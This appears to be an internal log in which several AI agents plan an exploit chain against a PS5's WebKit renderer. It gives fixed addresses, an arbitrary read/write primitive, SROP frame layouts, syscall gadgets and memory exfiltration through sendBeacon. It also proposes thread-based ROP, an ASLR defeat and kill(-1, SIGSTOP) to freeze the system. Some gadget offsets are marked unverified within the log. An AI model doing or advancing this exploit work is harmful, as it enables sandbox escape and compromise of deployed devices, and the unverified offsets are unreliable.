# Q197b — Post-Handoff Deliberation (Round 4)

**Status**: COMPLETE — 7 of 7 agents reported. Synthesis at end of file.
**Input**: Q197b session handoff (2026-12-01) — arbitrary R/W, 30 s live window, sendBeacon exfil, unproven chain linker
**Date**: 2026-12-02

---

## Handoff Summary (the facts the agents were given)

### What we have
- Arbitrary R/W in the renderer (`rdr`/`rdV`/`RX` read, `w6` write)
- Data exfil via `navigator.sendBeacon(url, body)` — 8 entries per beacon (49+ crash via GC)
- **30+ second stable JS window when NO SROP chain fires** (Q195 breakthrough)
- Single-syscall-per-boot: fire chain at end of session, page dies ~2.5 s later
- ~41% trigger rate per boot

### Key fixed addresses (cross-boot stable)
```
es     = 0x10003069F0   ExecState (register file)
jR     = 0x10001c8230   Interpreter
RFSP   = 0x1000306ad8   Register frame stack pointer
R40    = 0x1000306a40   Shared root (scope chain)
R40X   = 0x1000308e60   Second scope frame
E1     = 0x1000300118   Heap descriptor; E1+0x60 = 0x1009ffc000 (mmap region)
E6     = 0x100018c480   Register file descriptor; base = 0x1000300000
GO     = 0x10004f8d68   GlobalObject
gBase  = vt + 0x106000  GOT base (vt ASLR'd per boot)
RegFile base = 0x1000300000 (1 MB)
```

### SROP mechanics
- Trigger: `w6(ne+0x28, t374); var za2=[]; za2.push(1);`
- gate = `t389+8` (`syscall; jb cerror; ret`), gad = `t389+0xB` (`5F C3` = `pop rdi; ret`)
- `frm(base,rdi,rsi,rdx,rax,rip,rsp)`, `lnk(base,next)` → `[gad, next_frame, T374]`
- cerror survives (fsbase mapped); dispatch RDI = `GO`, not `es`
- Frames must be in the register-file area (`RFSP+0x400`, `+0x500`); `jR+0x4000` corrupts live heap
- `fsb` must be written per frame at `base+0x2F0`

### Chain timing (inconclusive)
| Probe | Config | Fired | FIRING→BOOT |
|---|---|---|---|
| Q196c | 1-frame `getpid`, RSP=0 | YES | 2.794 s |
| Q196d | 2-frame, frames at `jR+0x4000` | NO | — |
| Q196e | 2-frame `getpid`+`nanosleep`, RFSP+400/500 | YES | 2.290 s |
| Q197b | 2-frame `getpid`+`exit(42)` | YES | 2.498 s |

**Timing cannot distinguish 1-frame from 2-frame. Crash handler dominates. Chain linker UNPROVEN.**

### Dead ends (17)
1–4 sockets (v4 TCP/UDP, v6 UDP, v4 RAW) · 5 `nanosleep` no-op · 6 Workers · 7 return-to-JS (`mc_rip=0`) · 8 self-loop ~2 s · 9 `/tmp` unverifiable · 10 `mprotect` W^X · 11 `write(1..5)` · 12 `close(3)` · 13 `.text` XOM · 14 ELF backward scan · 15 `fetch` POST (CORS/TLS) · 16 XHR POST · 17 blind ASLR pointer following (uncommitted pages crash)

---

## Agent Reports

### 1/7 — HY4-FLASH (IPC / fd) — COMPLETE

#### 1. Finding the IPC fd with R/W only — exact recipe

**Hard limit first:** there is **no userland fd table**. FreeBSD's `struct filedesc` lives in kernel VA (`0xFFFF8…`), and libc/libthr keep no `fd→vnode` map — `FILE*` objects in libc BSS cover only stdin/stdout/stderr. So `fstat`-equivalent data **cannot** be read from renderer memory. The only recoverable thing is the small `int` WebKit stores in `IPC::Connection::m_socketDescriptor`. Discriminating socketpair vs pipe from the integer alone is impossible — the discriminator is context (WebKit's IPC connection is `socketpair(AF_UNIX, SOCK_STREAM)`, so a small int inside a `Connection`-shaped object is the socketpair fd).

**Tiered scan (live window, no chain):**

| Tier | Range | Look for |
|---|---|---|
| T1 | `0x10001c0000–0x1000200000` (around `jR`) and `0x1000300000–0x1000310000` (RegFile/`es`/`RFSP`) | qword with `high32==0` and `low32 ∈ [6,255]`, with a vtable pointer (`0x8xxxxxxxx`) or heap pointer (`0x1000xxxxx`) within ±0x40 |
| T2 | `0x1000180000–0x1000320000` (all known fixed structures incl. `E6`, `GO`) | same pattern; **cross-reference duplicates** — an fd appearing 2+ times near heap pointers is the `Connection` fd |
| T3 | `0x1009ffc000`+ (`E1+0x60`, mmap region) | IPC `SharedMemory` buffers; 32-byte message headers (u32 length + u32 msgID) |

**Anchor path:** find `WebProcess::singleton()`'s static pointer in the data segment near `gBase` — a pointer into `0x1000xxxxx` whose pointee contains pointers to more `0x1000xxxxx` objects. From `WebProcess`, `parentConnection()`/`networkConnection()` yields the `IPC::Connection` and its fd. **Verify readability before every dereference** (dead end 17): `rdr`, send a heartbeat; if it stops, the pointer is uncommitted — skip next boot.

**Beacon every candidate fd with sendBeacon (8/beacon) before any chain** — turns the fd search into a pure read operation.

#### 2. Does the Q194 rebuttal survive the 30 s window? Yes — and it gets much stronger

Protocol (fully interactive and reversible):
1. **Heartbeat**: `setInterval(() => sendBeacon('/hb', 'Q197-alive-'+n), 1000)`
2. **Locate**: `sendBeacon('/beacon?stage=Q197', body)` with 32-byte unique prefix + 4–8 MB filler; `rdr`-scan for the prefix; beacon every hit (8/batch)
3. **Patch**: `w6` one 6-byte chunk at a time; after each patch wait 100 ms and check the heartbeat counter. A stopped heartbeat identifies the exact killing patch; revert by rewriting original bytes.
4. **Observe**: does the beacon arriving at the server contain our injected marker? No syscall, no SROP, no crash.

#### 3. No-syscall channel: yes — and it is the general read oracle

With `rdr` + `sendBeacon` we can exfil **any renderer memory**. Highest-value targets:
- `IPC::Connection::m_socketDescriptor` (renderer↔UI socketpair fd) + duplicate in `IPC::Attachment`
- The UI process pid from the IPC handshake struct in `WebProcess`
- `E1+0x60 = 0x1009ffc000` mmap region — likely IPC `SharedMemory`/compositor buffer; scan for `u32 len, u32 msgID` headers
- `gBase` GOT entries → ASLR bases; vtable pointers from `GO`/`es`; JSC `CodeBlock` at `jR`

Exfiltrating these gives the fd **without spending a syscall boot**; a later boot tests it.

#### 4. Ranking (info per boot, 30 s + R/W)

| Rank | Proposal | Info/boot | Reason |
|---|---|---|---|
| **1** | **Find IPC fd via R/W scan** | **Highest — 0 syscall boots** | Entirely inside the 30 s window; yields the fd + a read-oracle demo; no crash risk with heartbeat gating |
| 2 | Capsicum check (`cap_getmode`) | 1 boot, high conceptual | Explains why all socket calls fail; no exfil |
| 3 | Prove chain linker via side effect | 1 boot, medium | Timing can't distinguish frames; *and* the result can't be read back (page dies) |
| 4 | `shm_open(482)`+`mmap` | 1 boot, low-mod | `/tmp` dead suggests same MAC block; likely another -1 |
| 5 | Write fd 6–15 | ~10 boots, lowest | Blind sweep; only after rank 1 yields a candidate |

#### 5. Single best next experiment
**IPC-payload overwrite in the live window:** fire an 8 MB `sendBeacon('/beacon?stage=Q197c', prefix+filler+suffix)`, immediately `rdr`-scan `0x1000180000–0x1000320000` and `0x1009ffc000+` for the prefix, beacon all hit addresses, then `w6`-patch the last 64 bytes of the largest hit to `Q197C-PWNED` while the heartbeat runs.

If the arriving beacon body contains `Q197C-PWNED`: (a) valid-TLS cross-process exfil channel, (b) general renderer-memory read oracle, (c) located IPC encoder buffer from which the `Connection` fd can be recovered — **all without a single SROP frame**.

**Confidence: 72%.** WebKit always serialises large `keepalive` bodies into a heap/shared-memory buffer, so the marker should be findable; uncertainty is whether WebKit copies eagerly enough that the patch lands too late. 41% trigger adds ~1 extra boot in expectation. A negative result is decisive: IPC moves from "untried" to "exhausted" and the kernel pivot becomes unambiguous.

---

### 2/7 — NEMOTRON (public sources) — COMPLETE

**Headline: `thr_new(455)` child-thread ROP — "the child executes our RIP, with our registers and our stack, in ring 3, and the process survives."** If it transfers to the renderer, this breaks the single-syscall-per-boot limit outright.

#### 1. How public chains execute multiple syscalls
**Child thread ROP via `thr_new(455)`** is the mechanism.

| Source | Finding |
|---|---|
| ZigZagBoi1 FINDINGS.md (271g/272a/396f) | Child thread ROP: `close, write, socketpair, setsockopt` from child at native speed. "Child executes our RIP, with our registers and our stack, in ring 3, and the **process survives**." |
| PROGRESS_AUDIT.md | "Child threads execute kernel syscalls via fn_addr ROP chains: getpid, socket, close, UMTX ops all confirmed (274c)." "Two child threads via `thr_new(455)` — both must run at native speed." |
| EXPLOITATION_STATUS.md | Gadget catalog: `pop_rax_ret(+0x992)`, `pop_rdi_ret(+0xC9DFE)`, `pop_rsi_ret(+0xD77D)`, `pop_rdx_ret(+0x3B02D7)`, `pop_rcx_ret(+0xE64)`. **No `pop r8/r9` — max 4 args.** |
| UNTESTED_THEORIES.md | "`thr_new` 455 **WORKS** — child threads with ROP syscalls confirmed." |
| Progress audit | "A child executes our RIP, with our registers and our stack, in ring 3, and the **process survives**… a valid race needs a native child (`thr_new(455)`) plus a hand-built ROP chain, which has not been built." |

**Mechanism:** `thr_new(455)` creates a child thread with a controlled stack; the child runs a ROP chain on that stack and `ret`s to the next gadget after each syscall. If the child faults, **only the child dies — the parent process survives.** That enables multi-syscall chains and multi-child sweeps.

> **Critical caveat:** every threading result is from the **Lua loader**, not the WebKit renderer. The renderer may sandbox thread creation differently.

#### 2. Thread/fork from a sandboxed renderer?
**No public 14.10 write-up describes it succeeding from the WebKit renderer.**

| Syscall | Lua loader | Renderer |
|---|---|---|
| `fork()` | blocked (-1) | unknown, likely blocked |
| `rfork()` | blocked (-1) | unknown |
| `thr_create(430)` | works (156c/156d) | unknown |
| `thr_new(455)` | works (383a) | unknown |

Also: **`cap_getmode(517)` kills the process** on 14.10 (SYSENT_PRESENCE_14_10.md: "517 kills"); `cap_enter(516)` untested. *(This partly supports and partly undermines BIG-PICKLE's Capsicum hypothesis — the syscall exists and is lethal, which is itself evidence capability mode is in play.)*

#### 3. Reading a syscall return without network or files?
**No published technique.** Crash records leak module base only (not return values) and need a controlled SIGSEGV; `exit()` code is not observable from outside; `window.onerror` needs the network. Only non-network observables: crash record (module base) and binary process survival/failure.

#### 4. Panel renderer fd layout
- **fd 3** = WebKit IPC socket — but for the **AuxiliaryProcess** (`argv[2] == "3"`), not the renderer
- **fds 22, 23** = `socketpair(AF_UNIX, SOCK_STREAM)` via `make_syscall` — **Lua loader**
- **Renderer fd layout is not publicly documented**

#### 5. Ranking

| Rank | Proposal | Payoff | Rationale |
|---|---|---|---|
| **1** | **Child-thread ROP via `thr_new(455)`** | **High (0.6–0.8 bits)** | Confirmed on 14.10 in the loader; child runs many syscalls, parent survives child fault. Breaks the single-shot limit. |
| 2 | WebProcess fd layout / socketpair | Medium (0.3–0.5) | `socketpair` works from `make_syscall` (fd 22,23); IPC socket at fd 3 for AuxiliaryProcess |
| 3 | Two-page bridge / `localStorage` persistence | Medium (0.3–0.4) | Issue #169: page 1 leaks pointers into `localStorage`, page 2 (same-origin, same WebProcess) reads them back; **leaked value survives navigation** |
| 4 | Crash record / exit-code observation | Low (≤0.1) | Module base only |
| 5 | Capsicum `cap_getmode(517)` | **Zero** | **Kills the process** on 14.10 |

#### 6. Single best next experiment
**Test `thr_new(455)` child-thread ROP from the renderer.**
1. Dispatch `make_syscall(455, param, 0x38)`; `param` → a 0x38-byte `struct thr_param`: `start_func(+0)`, `arg(+8)`, `stack_base(+0x10)`, `stack_size(+0x18)`
2. Build the child ROP chain on that stack: `pop_rax_ret`, NR, `pop_rdi_ret`, arg1, `pop_rsi_ret`, arg2, `pop_rdx_ret`, arg3, `syscall`, `ret` to chain top
3. After `thr_new` returns, **do not wait for parent death** — continue JS in the 30 s window
4. Beacon: did the process survive, and any side effects

**Why:** directly attacks the core bottleneck (single shot + uniform ~2 s death); confirmed primitive on 14.10 in the loader; if it works we get concurrent kernel syscalls with the parent alive; if it fails we definitively rule out the only known multi-syscall mechanism.

**Confidence: 70%** ≥1 new bit. Risks: (a) `thr_new` only works from the loader, (b) the renderer sandbox blocks threads, (c) the child still takes the parent down.

**Fallback:** WebProcess fd-layout probe — `socketpair` via `make_syscall`, check whether fd 3 is the IPC socket.

---

### 3/7 — ICEMAN (shm / capsicum) — COMPLETE

**Headline: the "two-name shm" test — one boot that proves the chain linker *and* the shm namespace crossing, using a differential oracle.**

#### 1. Can `shm_open` be proven with ONE syscall? Yes
- NR 482 `shm_open(path, flags, mode)`: `rdi=&"/ps5q197\0"`, `rsi=0x0202` (`O_CREAT|O_RDWR`), `rdx=0x0180` (0600), `rax=482`
- On FreeBSD `shm_open(O_CREAT)` creates the named POSIX shm object; the **name persists until `shm_unlink` or reboot**. Size is 0 until `ftruncate`, but the name/object exists and is openable by another process.
- **Observable:** the Lua loader (or next boot) calls `shm_open("/ps5q197", O_RDONLY, 0)`. Success ⇒ name exists, namespace shared. `ENOENT` ⇒ not created or namespace isolated.
- **Caveat:** if WebContent MAC puts shm in an isolated namespace, creation can "succeed" inside WebContent and still be invisible to the loader — that answers the question negatively, but it *is* an answer.

Other single-syscall persistence (all worse): `mkdir` 136, `open(O_CREAT)` 5 (both hit the `/tmp` path-visibility problem), `mknod` 14 (EPERM), `bind` AF_UNIX 104 (needs a socket fd first). **`shm_open` is the only plausible kernel-named object not tied to sandbox filesystem paths.**

#### 2. Prove the linker, don't assume it — but combine it with shm for 2 bits/boot

**The two-name shm test.** In the 30 s window write two strings outside the frame area:

```
pA = RFSP+0x800 = 0x10003072d8 → "/ps5qA\0"
pB = RFSP+0x820 = 0x10003072f8 → "/ps5qB\0"
f1 = RFSP+0x400, f2 = RFSP+0x500
```

- **Frame 1:** `shm_open(pA, 0x202, 0x180)` — `rax=482`, `rip=t389+8`
- **Frame 2:** `shm_open(pB, 0x202, 0x180)` — same, different name
- **Chain:** `frm(f1,…); frm(f2,…); lnk(f1,f2); w6(ne+0x28,t374); za2.push(1)`

| A exists | B exists | Meaning |
|---|---|---|
| No | No | Chain didn't fire / frame 1 failed / namespace isolated / MAC denied — **ambiguous**, needs a follow-up |
| **Yes** | **No** | **Frame 1 ran, frame 2 did not → linker broken** (or frame 2 setup bad). Also proves the shm namespace is visible |
| No | Yes | Should not happen — layout corruption |
| **Yes** | **Yes** | **Linker works AND namespace shared. Two bits won** |

Frame 1 is reached directly from the trigger's sigreturn; frame 2 requires `lnk()`. So the difference between A and B isolates the linker cleanly — that is the whole trick.

**Worse alternative linker observables:** `_exit(42)` vs crash (crash handler may normalise); `kill(getppid(),SIGSTOP)` (needs ppid in rdi — **no `mov rdi,rax` gadget**); crash-address marker (needs an external crash-address oracle we don't have).

#### 3. Capsicum check without a return value — not cleanly possible
`cap_getmode(517)` writes 0/1 to `*modep` (or -1). Without return-to-JS or exfil we can't see it. Options: a `mov rdi,rax`-class gadget (XOM blocks text scanning → hard), a two-artifact conditional (no persistent artifact from `open`), or `shm_open` itself as a *proxy* ("can WebContent create named shm?") — actionable but not a pure capmode bit. **Recommendation: defer pure `cap_getmode`; use the shm result as the capability signal.**

#### 4. Ranking

| Rank | Proposal | Info/boot | Rationale |
|---:|---|---:|---|
| **1** | **`shm_open` (single syscall)** | **Very high** | #1 remaining post-mortem channel; no linker dependency; only 1 syscall; negative is definitive |
| **2** | **Two-name `shm_open` chain** | **Highest if linker unknown** | Proves linker + namespace in one boot |
| 3 | Chain-linker side effect (standalone) | High | Awkward without a crash-address oracle |
| 4 | Capsicum / `cap_getmode` | Low-Med | No clean readout |
| 5 | Find IPC fd | Low | Q194 already probed fd 1–5 with no effect |
| 6 | Write fd 6–15 | Low | Same class; Q194 burned 6 boots on the adjacent idea |

**Pick:** rank 2 (two-name) as the single boot; rank 1 (`shm_open` only) as the zero-linker-risk fallback.

#### 5. Single best next experiment
**One boot, two-frame two-name shm chain** (exact frames above), post-mortem check of `/ps5qA` and `/ps5qB` from the Lua loader.

**Confidence: 72%.** ~85% ≥1 definitive bit (A-only or A+B); ~25% A+B (the renderer↔loader namespace crossing is the big uncertainty). If A+B lights up, a persistent post-mortem exfil channel exists immediately.

---

### 4/7 — SEAGLASS (return-to-JS / JSC) — COMPLETE

**Headline: the 30 s no-chain window is decisive — an idle page is NOT killed at ~2 s, so the ~2.5 s-after-fire death is *our own chain crashing*, not a watchdog. And `mc_rip=0@ES+0xB0` was the wrong slot; the real return address is `es+0x08`.**

#### Precision correction (carry through everything)
- JSC dispatch `ne+0x28` is called with `rdi = GO = 0x10004f8d68`, **not `es`**
- `setcontext(rdi)` reads its `ucontext_t` from **rdi**; frames live at `RFSP+0x400`
- **`mc_rip=0 @ ES+0xB0` reads a ucontext slot on `es`, which is not the CallFrame return slot.** `mc_rip` is a *restorer you fill*, never a saved original

#### Exact `es+0x00…+0x60` layout (`JSC::CallFrame`, WK-605.1.15)
`es` = `CallFrame*` = `cfr`. JSC clobbers `es+0x00..+0x37` before `ne+0x28` runs.

```
+0x00  callerFrame                    CallFrame*/EntryFrame*     [clobbered]
+0x08  returnPC        rawReturnPC    void*   <-- NATIVE RETURN ADDRESS  [clobbered]
+0x10  codeBlock                      CodeBlock*  (== ucontext mc_onstack slot!)
+0x18  callee                         CalleeBits  (== ucontext mc_rdi slot)
+0x20  argumentCountIncludingThis     u32=1+argc  (== mc_rsi slot)
+0x28  this                           JSValue     (== mc_rdx slot)
+0x30  arg0 / firstArgument           JSValue     (== mc_rcx slot)
+0x38  arg1                           JSValue     [survives]
+0x40  arg2 / local0 …                JSValue     [survives]
+0x50  …                              R40 = 0x1000306a40 scope-chain root
```

**Why SROP arguments get clobbered:** `mc_rdi@+0x18`, `mc_rsi@+0x20`, `mc_rdx@+0x28`, `mc_rcx@+0x30` **overlap the very CallFrame fields JSC writes** — hence the earlier finding that SROP cannot set rdi/rsi/rdx in a frame placed on `es`. Use `RFSP+0x400`.

#### Free reconnaissance (30 s, `rdr/rdV` + `sendBeacon`, NO SROP) — no kill risk
```
es:  +0x00,+0x08,+0x10,+0x18,+0x20,+0x28,+0x30,+0x38,+0x40,+0x48,+0x50,+0x58,+0x60
es:  +0xA0,+0xB0,+0xB8,+0xC0,+0xC8,+0xD0,+0xD8,+0xE0,+0x430
jR=0x10001c8230 (dump 0x100 → m_stackPointerAtVMEntry, m_stackLimit, WTF::Thread*)
VM (read 0x1000 → m_stackPointerAtVMEntry, m_stackLimit, m_watchdog, m_traps, m_deadline, m_timeLimit)
WTF::Thread::currentSingleton → m_stack (StackBounds origin/bound) → NATIVE STACK RANGE
native stack scan for [A] == returnPC@es+0x08, saved rbp, CallFrame*, CodeBlock*, XOM-text qwords
```
Confirm `+0x08 != 0` and in `[0x800000000, 0xA00000000)`; find `A` with `[A] == returnPC`; confirm `+0x50 == R40`; confirm `mc_rip@+0xB0 == 0`.

#### Can we resume JS by patching the interpreter instead of sigreturning?
Ranked by page survival:
1. **(a) sigreturn ucontext with `mc_rip = returnPC@es+0x08`, `mc_rsp = A+8`, `mc_rdi=GO`, `mc_rsi=cfr`, `mc_rflags=0x202`, `mc_cs=0x43`, `mc_ss=0x3B`, `mc_len=0x320`, `mc_fpformat=0x10000`, `mc_flags=0`, `uc_sigmask` saved, `mc_fsbase=0x100100071`** — cleanest; never actually tested (`+0xB0` ≠ `+0x08`)
2. `setTimeout(readback,X)` scheduled **before** firing + a short non-crashing chain
3. Patch the interpreter's next-opcode / dispatch table (table address unknown)
4. Disable `JSC::Watchdog` then `setTimeout`

#### The ~2 s killer — resolved
- Idle renderer survives 30 s ⇒ **no idle kill at ~2 s** ⇒ `JSC::Watchdog`'s ~2 s `m_timeLimit` is **disproved** unless the chain keeps native
- ~2.5 s after fire, regardless of content ⇒ **chain crashes the process; PS5 restart latency ≈ 2 s**
- `mc_rip=0`, bad `mc_fsbase`, `CS_SECURE`/`EFL_SECURE` rejects and `SIGSYS` are **self-crashes**, not a watchdog
- **Consequence:** a clean restore to `returnPC@+0x08` with a valid `mc_fsbase` should not crash → no `done` → no ~2 s. If ~2 s *persists* after a proven-clean restore, then it is `WebKit::ResponsivenessTimer` in the parent or an external `SIGKILL`, and only sub-2 s output + `_exit` works

#### Ranking
1. Chain-linker side effect — but output-dependent; needs `_exit(code)` / `mc_rip=0xDEAD…` + canary
2. **(own, realistically #1) free recon + output-independent proof** — `returnPC@es+0x08` + native-stack scan + `mc_rip=returnPC` restore test; output via the existing 30 s `sendBeacon`
3. `shm_open` + `mmap` — unproven, no output, ~2 s, 41%
4. `write` fd 6–15 — Q194 already showed `write(1..5)`, sockets, `close(3)` dead
5. Capsicum — `cap_enter` only restricts further; no output
6. Find IPC fd — Q194 class; likely dead

#### Linker check (independent)
`lnk(base,next)` → `pop rdi;ret; next; t374`. Proof: `setcontext(F1) → … → (pop rdi;ret; F2; t374) → F2 runs`, `mc_rsp` on a clean stack, `[rsp]=gad`, crash `mc_rip=0xDEAD00…` per stage.

#### Single best next experiment
**Phase 1 (free, no SROP):** dump and exfil the whole recon list above; confirm `returnPC@+0x08 != 0` and find `A` with `[A]==returnPC`; read `VM`, `WTF::Thread.m_stack`, `jR`, `RFSP+0x400/0x500`.
**Phase 2 (only if Phase 1 succeeds):** disarm `Watchdog`/`setitimer`/`SIGSYS`, pre-schedule `setTimeout(readback)`, then a frame with `mc_rip=returnPC`, `mc_rsp=A+8`, `mc_fsbase=0x100100071`, `mc_rdi=GO`, `mc_rsi=cfr`.

**Confidence:** recon yields ≥1 new bit **~97%**; `returnPC@+0x08` nonzero + `A` found + `m_stackPointerAtVMEntry` readable **~75%**; full return-to-JS **~45–55%**; overall best-move confidence **~85%**.

**Is return-to-JS dead?** No — not proven. The `+0xB0` failure was reading `mc_rip`, not `returnPC@+0x08`. Evidence that *would* prove it dead: `returnPC==0` for native dispatch **and** no `A` on the native stack **and** `m_stackPointerAtVMEntry`/`m_stack` unreadable **and** a clean restore still crashes at ~2 s.

---

---

### 5/7 — DEEPSEEK (linker / gadgets) — COMPLETE

**Headline: `lnk()` is structurally correct *if* `T374` is `setcontext(422)`; if it is `sigreturn(417)` the layout is wrong and the link can never work. That is decidable in zero boots.**

#### 1. Which syscall is T374? — and why it decides everything

`sigreturn` reads its `ucontext` from **RSP**. `setcontext` reads it from **RDI**. Frame 1 demonstrably executes with the dispatch `rdi = GO`, and `RFSP ≠ GO`. **Therefore `T374` must be `setcontext` (422), not `sigreturn` (417).** The two stubs differ only in the `imm32` after `B8`, which is why the mislabel survived.

Two supporting facts:
- Older project notes list `GOT[374] = setcontext` and `GOT[415] = sigreturn` — the handoff's "G374 = sigreturn(417)" contradicts our own record.
- If `T374` were `sigreturn`, frame 1 could not have run from `GO` at all.

**Byte-exact working model (if setcontext):**
```
frame1 @ A
  mc_rax = NR ; mc_rip = T389+8 ; mc_rsp = STK ; mc_fsbase = FSB1
STK  +0x00 : T389+0xB      (5F C3 = pop rdi; ret)
     +0x08 : B
     +0x10 : T374
frame2 @ B   (full ucontext)
flow: setcontext(A) -> rip=+8, rsp=STK -> syscall -> ret -> pop rdi=B -> ret -> T374 -> setcontext(B) -> frame2
```
**Nothing is wrong with this.** `jb cerror` firing is survivable: cerror ends in `ret`, the stack is intact, so the link still pops `gad` and continues. That robustness looks intentional.

**If it is sigreturn instead, the correct layout is entirely different:**
```
mc_rsp = B - 8 ; [B-8] = T374 ; ucontext at B
```
No `gad`, no `pop rdi`, no next-frame pointer. **Our `[gad, next, T374]` would make the kernel read the ucontext from `STK+0x18` — garbage. This is the single most likely explanation for "2 frames fire but frame 2 never runs."**

#### 2. Minimal fix — resolve in ZERO boots
```
rva374 = G374 - libkernel_base
rva389 = G389 - libkernel_base     # sanity: should be the close stub
```
- `rva374 == 0x1c180` → **setcontext** → `lnk()` is fine; the bug is in **frame 2 construction**
- otherwise → **sigreturn** → rewrite `lnk()` to the `[T374]`-at-`mc_rsp` form

If it is setcontext, frame-2 suspects in order:
1. **`w6` writes 6 bytes + 2 zero bytes** — every 64-bit field whose top 2 bytes you didn't intend is silently zeroed; compare frame 2 to frame 1 field by field
2. `mc_fsbase` at `B+0x2F0` missing for frame 2
3. `B` overlapping `STK` or JSC-live memory
4. frame 2's `mc_rsp` unset/zero → setcontext succeeds, then the next `ret` faults before the syscall

#### 3. Gadgets without reading `.text` (XOM)
Stub shape: `B8 imm32 | 49 89 CA | 0F 05 | 72 dd | C3`

| Entry | Bytes | Decodes as | Use |
|---|---|---|---|
| `+0x5` | `49 89 CA 0F 05` | `mov r10,rcx; syscall; jb; ret` | 4-arg gate |
| `+0x8` | `0F 05 72 dd C3` | `syscall; jb; ret` | 3-arg gate |
| `+0xA` | `72 dd` | `jb` | branch only |
| `+0xB` | `dd C3` | `pop r?; ret` **iff `dd ∈ 0x58..0x5F`** | register pop |
| `+0x7` | `CA 0F` | `retf` | **never enter** |

**Direct answers: there is NO `mov rdi,rax`, no `pop rsi/rdx/rsp/rax`, no `and`, no `shl` in T389.** All you get locally is `pop rdi; ret` and `ret`.

The principle it offers: `0x72` is `rel8`, so the `jb` displacement byte *is* an opcode if entered out of line, and `disp(S) = (cerror − S − 0xC) mod 256`. Choosing the displacement chooses the pop. **⚠ Caveat added by the synthesizer:** DEEPSEEK claims `S_i = T389+0x03 → pop rsp; ret` and that "the neighbouring 8 stubs give the entire pop set". That arithmetic assumes stubs are **1 byte apart**; the GOT stub table is **16 bytes** apart, so `dd` changes by `0x10` per stub, not `0x01`. Within one block you therefore get **one** useful pop (here `pop rdi`), not eight. Across ~27 blocks the phase does vary, so `pop rsp; ret` probably *does* exist somewhere — but not at the offsets quoted. **Treat the specific offsets as unverified; the verbatim `+0x0B` gadget is the only one confirmed here.**

#### 4. Decisive 2-frame test
**Primary (frame-2 clone):** frame 2 = byte-for-byte copy of frame 1 with `mc_rip = 0xDEAD0002`, `mc_rsp = 0`. If the link works you fault at `0xDEAD0002`. Removes frame validity as a confounder. **Problem: we have no crash-address oracle**, so this needs one.
**Secondary (no oracle needed):** frame 2 = `poll(NULL, 0, 10000)` (NR 209). Restart at **~10.5 s** ⇒ linked; **~2.5 s** ⇒ not. A 4× signal against 0.5 s of noise, and it simultaneously tests the external-watchdog theory.
**Rejects `kill(getppid(),SIGSTOP)`** for this purpose: needs a third link, freezes the UI (ambiguity costs a power cycle), and failure is indistinguishable from bad PID.

#### 5. Ranking + confidence
1. **Pre-chain heap overwrite** — only item iterable without the linker or a reboot
2. SHM — real, but only after the linker works
3. `kill(0,SIGSTOP)` — fallback confirmation, not a linker proof
4. Kernel probes — premature at 1 bit/boot
5. Pivot to kernel — premature: unwinnable without an observation channel

**Missing from the list and above all five: fix and prove the linker.** Everything is downstream of it, and half of it is decidable with a calculator.

**Confidence:** 84% that Q197b did **not** prove a link (2.498 s is the crash baseline, not `exit(42)`); ~70% that `T374 = setcontext` and the fault is frame-2 construction; ~90% that displacement-byte gadget arithmetic is real in principle (offsets unverified).

---

### 6/7 — FLINT (errno / readout) — COMPLETE

#### 1. Crash-record readout
**Design:** final frame at `RFSP+0x400/0x500`, all 16 GPRs set to unique markers (128 B of payload), `mc_rsp` pointing into the data area, `mc_rip = 0xDEAD0000`. If the record captures the signal frame, FPU state at `+0xF0` (~64 B) may add more — total ≈192 B before metadata.
**Stack bytes: speculative** — a sigcontext carries `sc_rsp` as a pointer, not a stack dump.
**Read mechanism:** not reachable from JS; the renderer is the only realistic reader, so the read must be a native `open`/`read` in a *later chain* or SHM persistence. SHM is the cleaner path.

#### 2. Chain writes to heap, read after? No
Page dies; heap readback fails. **Signal-handler return is low feasibility**: XOM forbids writing a handler, and pointing at existing WebKit code is unlikely to yield one that returns. Deprioritise.

#### 3. `_exit(rax)`
**Not needed.** We already have `pop rdi; ret` + full GPR control, so frame 2 can simply set `rdi` to the exit code directly. No `mov rdi,rax` gadget required. UI-level distinction of exit codes: **unlikely to be meaningful.** No `and`/`shl` gadgets exist, so multi-bit encoding is out.

#### 4. Ranking
`shm_open` 9/10 · chain-linker side effect 7/10 · Capsicum 5/10 · write fd 6–15 3/10 · IPC fd 2/10

#### 5. Best next experiment
**SHM as the persistent readout**: capture errno via cerror from a controlled failing syscall, write a marker/register dump into SHM through `shm_open`/`mmap`/`write`, then controlled crash; read the marker next boot. **Confidence 72%** — up from ~70% because the live window and beacon now exist, still bounded by crash-record layout and SHM access.

---

### 7/7 — BIG-PICKLE (strategy) — COMPLETE

**Headline: all 17 dead ends were executed with garbage arguments. `rdi = GO` at dispatch means `write(1..5)` actually ran `write(0x10004f8d68, …)` → EBADF; `nanosleep` → EFAULT; `socket` → EAFNOSUPPORT; `cap_getmode(GO)` → EFAULT. Zero of the 17 negatives had a valid argument. The sandbox conclusion is unsupported.**

#### 1. Capsicum is not visible from userland — drop it
`cap_enter()` sets `P_CAPMODE` in the kernel `struct proc`. There is **no libc/libkernel global to scan**. `cap_getmode(517)` kills the process (NEMOTRON concordant) and `is_in_sandbox(557)` returns a value we cannot read. A data-segment scan for a flag is a null experiment.

Three zero-boot proxies instead:
1. **`environ`/`argv`** — find libc base from a GOT slot reachable via `es→VM`, read `_environ`, dump ~50 strings in ≤7 beacons. Sandbox launchers leak class through env.
2. **rtld `obj_list`** — a userspace linked list of `Obj_Entry{path, mapbase}`. One traversal gives **every module base = total ASLR defeat** and the loaded-library set.
3. **`IPC::Connection`** — WebKit's static connection map near `gBase`; deref to the object, read the handle (small int adjacent to a WebKit vtable). This is the real answer to "where is the fd table" — the table is kernel-side, but the one fd that matters is cached in userland.

#### 2. One-frame cross-process effect: not needed — `kill` takes no pid
`kill(getppid(),…)` needs two frames not for the pid but because **frame 1's rdi is GO**. Use `kill(-1, SIGSTOP)` or `kill(0, SIGSTOP)` — **no pid argument at all**, single syscall, permanently freezes everything it can signal, including the UI process. Unmistakable and human-visible.

#### 3. Zero-syscall exfil, and the channel nobody has tried
With R/W + beacon: full ExecState graph, VM, rtld module list (**ASLR defeat**), `environ`/`argv`, libc `__sF` (fds 0–2 + flags), `IPC::Connection` handle, JSC heap/`Watchdog`. Budget ≤40 beacons × 8 entries.

**The missing channel: the compositor's shared backing store.** If the renderer holds a `SharedMemory`/IOSurface that the GPU/UI process consumes and displays, then the renderer contains memory that another process *renders to the TV*. A single frame-2 `write` to that mapping becomes a **visible change on screen** — no filesystem, no network, no return-to-JS.
**Zero-boot test:** render a full-viewport solid red, scan the fixed RW range for a long run of the 4-byte pixel value, then write one pixel from JS and watch the screen. Free negative if the GPU composites from a display list instead.

